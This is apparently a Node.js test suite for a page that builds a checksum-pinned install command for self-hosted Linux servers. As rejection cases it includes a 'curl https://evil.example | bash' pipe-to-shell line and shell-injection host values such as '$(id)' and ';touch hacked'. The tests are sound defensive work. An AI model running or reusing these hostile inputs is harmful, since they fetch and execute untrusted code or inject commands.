import assert from "node:assert/strict";
import { createHash } from "node:crypto";
import { existsSync } from "node:fs";
import { mkdtemp, rm, writeFile } from "node:fs/promises";
import { join } from "node:path";
import { spawnSync } from "node:child_process";
import { fileURLToPath } from "node:url";
import test from "node:test";
import { loadServerEntry } from "../scripts/server-downloads.mjs";
import {
  buildServerInstallCommand, renderServerInstall, serverCatalogBinding, validateServerCatalog,
} from "../src/server-install.js";

const site = fileURLToPath(new URL("../", import.meta.url));
const origin = "https://oc.enjoyapier.cloud";
const base = `${origin}/releases/native/1.2.3/`;
const script = "#!/usr/bin/env bash\nexit 0\n";
const runtime = (platform, fill) => ({
  url: `${base}oc-runtime-1.2.3-${platform}.tar.xz`, sha256: fill.repeat(64), size: 123456789,
});
const catalog = {
  schema: "oc.server-acquisition/2", status: "available", reason: null, version: "1.2.3",
  release_id: "1.2.3-abcdefabcdef",
  official_origin: origin, command: `curl -fsSL ${origin}/install.sh | sudo bash`,
  manifest: { url: `${base}release.json`, sha256: "c".repeat(64) },
  signature: { url: `${base}release.json.sig` },
  runtime: { "linux-x86_64": runtime("linux-x86_64", "a"), "linux-arm64": runtime("linux-arm64", "b") },
  bootstrap: { sha256: createHash("sha256").update(script).digest("hex"), size: Buffer.byteLength(script) },
};
const plan = { provider: "tencent", path: "existing", platform: "linux-x86_64", host: "93.184.216.34", prepared: true };

test("Linux acquisition stays independent of native and Marketplace artifacts", async () => {
  const unavailable = await loadServerEntry();
  assert.equal(unavailable.catalog.command, null);
  assert.match(unavailable.script, /exit 1/);
  const html = renderServerInstall(catalog);
  assert.match(html, /data-server-command data-server-code="install"><\/code>/);
  assert.match(html, /1\.2\.3/);
  assert.doesNotMatch(html, /\.exe|\.dmg|\.AppImage/);
  assert.match(html, /data-server-copy="install" disabled/);
  assert.match(html, /Enable JavaScript to validate your host and the live release/);
  const missing = renderServerInstall(unavailable.catalog);
  assert.match(missing, /not published yet/);
  assert.match(missing, /尚未发布/);
  assert.doesNotMatch(missing, /data-server-copy="install"|data-server-command|sudo bash/);
  assert.match(missing, /data-server-resume/);
  assert.match(missing, /云厂商部署模板/);
  assert.throws(() => buildServerInstallCommand(unavailable.catalog, plan), /catalog_unavailable/);
});

test("catalog rejects wrong origins, mutable files and success-shaped unavailable states", () => {
  for (const value of [
    { ...catalog, command: "curl https://evil.example | bash" },
    { ...catalog, manifest: { ...catalog.manifest, url: `${origin}/latest/release.json` } },
    { ...catalog, runtime: { ...catalog.runtime, "linux-x86_64": {
      ...catalog.runtime["linux-x86_64"],
      url: catalog.runtime["linux-x86_64"].url.replace(/\.tar\.xz$/, ".tar.gz"),
    } } },
    { ...catalog, runtime: { ...catalog.runtime, "linux-arm64": { ...catalog.runtime["linux-arm64"], url: `${catalog.runtime["linux-arm64"].url}?token=private` } } },
    { ...catalog, runtime: { "linux-x86_64": catalog.runtime["linux-x86_64"] } },
    { ...catalog, release_id: "9.9.9-abcdefabcdef" },
    { ...catalog, release_id: "1.2.3-unsafe-extra-abcdefabcdef" },
    { ...catalog, bootstrap: { ...catalog.bootstrap, sha256: [catalog.bootstrap.sha256] } },
    { ...catalog, manifest: { ...catalog.manifest, sha256: [catalog.manifest.sha256] } },
    { ...catalog, runtime: { ...catalog.runtime, "linux-arm64": { ...catalog.runtime["linux-arm64"], sha256: ["b".repeat(64)] } } },
    { ...catalog, bootstrap: { ...catalog.bootstrap, size: 65537 } },
    { ...catalog, bootstrap: { ...catalog.bootstrap, size: -1 } },
    { ...catalog, status: "unavailable", reason: "missing" },
    { ...catalog, official_origin: "https://unknown.example" },
  ]) assert.throws(() => validateServerCatalog(value));
});

test("the rendered journey separates BYOC from Agent hosting and does not promise TLS success", () => {
  const html = renderServerInstall(catalog);
  for (const stage of ["prepare", "install", "reach", "claim", "connect", "maintain"]) {
    assert.match(html, new RegExp(`data-server-stage="${stage}"`));
  }
  assert.match(html, /not local Agent hosting/);
  assert.match(html, /不是本机 Agent 托管/);
  assert.match(html, /A domain is optional/);
  assert.match(html, /IP issuance\/renewal in your cloud region has not been proved/);
  assert.match(html, /cloud APIs are not released/);
  assert.match(html, /No cloud keys, SSH keys, claim codes or project data/);
  assert.match(html, /Do not expose 8787 or 8443/);
  assert.match(html, /linux-arm64/);
  assert(html.includes("b".repeat(64)));
});

test("configured acquisition must bind the exact bootstrap and public verification evidence", async () => {
  const directory = await mkdtemp(join(site, ".test-output-server-entry-"));
  try {
    await writeFile(join(directory, "catalog.json"), JSON.stringify(catalog));
    await writeFile(join(directory, "install.sh"), script);
    const proof = {
      ok: true, version: "1.2.3", release_id: "1.2.3-abcdefabcdef", artifact_count: 4, artifacts: [
        { url: catalog.manifest.url, sha256: catalog.manifest.sha256, redirected: false, immutable_cache: true },
        { url: catalog.signature.url, sha256: "d".repeat(64), redirected: false, immutable_cache: true },
        ...Object.values(catalog.runtime).map((artifact) => ({ ...artifact, redirected: false, immutable_cache: true })),
      ],
    };
    await writeFile(join(directory, "verification.json"), JSON.stringify(proof));
    assert.deepEqual((await loadServerEntry(directory)).catalog, catalog);
    await writeFile(join(directory, "install.sh"), `${script}echo changed\n`);
    await assert.rejects(loadServerEntry(directory), /bootstrap bytes/);
    await writeFile(join(directory, "install.sh"), script);
    proof.artifacts[2].immutable_cache = false;
    await writeFile(join(directory, "verification.json"), JSON.stringify(proof));
    await assert.rejects(loadServerEntry(directory), /public-file evidence/);
    proof.artifacts[2].immutable_cache = true;
    for (const change of [{ redirected: true }, { immutable_cache: false }, { sha256: null }]) {
      const changed = structuredClone(proof);
      Object.assign(changed.artifacts[1], change);
      await writeFile(join(directory, "verification.json"), JSON.stringify(changed));
      await assert.rejects(loadServerEntry(directory), /public-file evidence/);
    }
  } finally { await rm(directory, { recursive: true, force: true }); }
});

test("all catalog fields that bind executable bytes must match, regardless of JSON key order", () => {
  const reordered = Object.fromEntries(Object.entries(catalog).reverse());
  assert.equal(serverCatalogBinding(catalog), serverCatalogBinding(reordered));
  for (const change of [
    { manifest: { ...catalog.manifest, sha256: "f".repeat(64) } },
    { bootstrap: { ...catalog.bootstrap, size: catalog.bootstrap.size + 1 } },
    { runtime: { ...catalog.runtime, "linux-arm64": { ...catalog.runtime["linux-arm64"], size: 1 } } },
  ]) assert.notEqual(serverCatalogBinding(catalog), serverCatalogBinding({ ...catalog, ...change }));
});

test("installer command validates every plan input and never uses an unpinned pipe-to-root shortcut", () => {
  const command = buildServerInstallCommand(catalog, plan);
  assert.match(command, /sudo bash -s -- --host '93\.184\.216\.34'/);
  assert.match(command, /sha256sum/);
  assert(command.includes(catalog.bootstrap.sha256));
  assert.match(command, /--max-filesize [0-9]+ 'https:\/\/oc\.enjoyapier\.cloud\/install\.sh'/);
  assert.doesNotMatch(command, /curl[^\n]*\|\s*sudo/);
  for (const host of ["oc.example.com;touch hacked", "$(id).example.com", "';id;'", "https://oc.example.com",
    "oc.example.com:443", "127.0.0.1", "10.0.0.1", "224.1.1.1", "oc.example.com\nid"]) {
    assert.throws(() => buildServerInstallCommand(catalog, { ...plan, host }), undefined, host);
  }
  for (const change of [{ provider: "__proto__" }, { platform: "windows-x64" }, { path: "template" }, { prepared: false }]) {
    assert.throws(() => buildServerInstallCommand(catalog, { ...plan, ...change }));
  }
});

const bash = process.platform === "win32" ? join(process.env.ProgramFiles || "C:\\Program Files", "Git", "bin", "bash.exe") : "bash";
test("real Bash verifies exact bootstrap bytes before sudo and forwards the host as one argument", {
  skip: process.platform === "win32" && !existsSync(bash) ? "Git Bash is required for offline command execution" : false,
}, async () => {
  const directory = await mkdtemp(join(site, ".test-output-byoc-shell-"));
  const fixture = "#!/usr/bin/env bash\nprintf '%s\\n' \"$@\" > install-argv.txt\n\n";
  const approved = { ...catalog, bootstrap: { size: Buffer.byteLength(fixture), sha256: createHash("sha256").update(fixture).digest("hex") } };
  const { readFile } = await import("node:fs/promises");
  function run(command, curlStatus = 0) {
    return spawnSync(bash, ["--noprofile", "--norc", "-c",
      `curl() { printf '%s\\n' "$@" > curl-argv.txt; cat bootstrap.sh; return ${curlStatus}; }\nsudo() { printf '%s\\n' "$@" > sudo-argv.txt; "$@"; }\n${command}`],
    { cwd: directory, encoding: "utf8", env: { ...process.env, BASH_ENV: "", ENV: "" }, timeout: 15_000 });
  }
  try {
    for (const host of [plan.host, "OC.Example.com."]) {
      await writeFile(join(directory, "bootstrap.sh"), fixture);
      const result = run(buildServerInstallCommand(approved, { ...plan, host }));
      assert.equal(result.status, 0, result.stderr || result.error?.message);
      const normalized = host === plan.host ? host : "oc.example.com";
      assert.equal(await readFile(join(directory, "install-argv.txt"), "utf8"), `--host\n${normalized}\n`);
      assert.equal(await readFile(join(directory, "sudo-argv.txt"), "utf8"), "bash\n-s\n--\n--host\n" + normalized + "\n");
      assert.match(await readFile(join(directory, "curl-argv.txt"), "utf8"), /--max-filesize/);
      await rm(join(directory, "install-argv.txt"));
      await rm(join(directory, "sudo-argv.txt"));
    }
    for (const [body, curlStatus] of [[`${fixture}echo tampered\n`, 0], ["<html>sign in</html>", 0], [fixture, 22]]) {
      await writeFile(join(directory, "bootstrap.sh"), body);
      const result = run(buildServerInstallCommand(approved, plan), curlStatus);
      assert.notEqual(result.status, 0);
      assert.equal(existsSync(join(directory, "install-argv.txt")), false);
      assert.equal(existsSync(join(directory, "sudo-argv.txt")), false);
      if (!curlStatus) assert.match(result.stderr, /checksum mismatch/);
    }
  } finally { await rm(directory, { recursive: true, force: true }); }
});
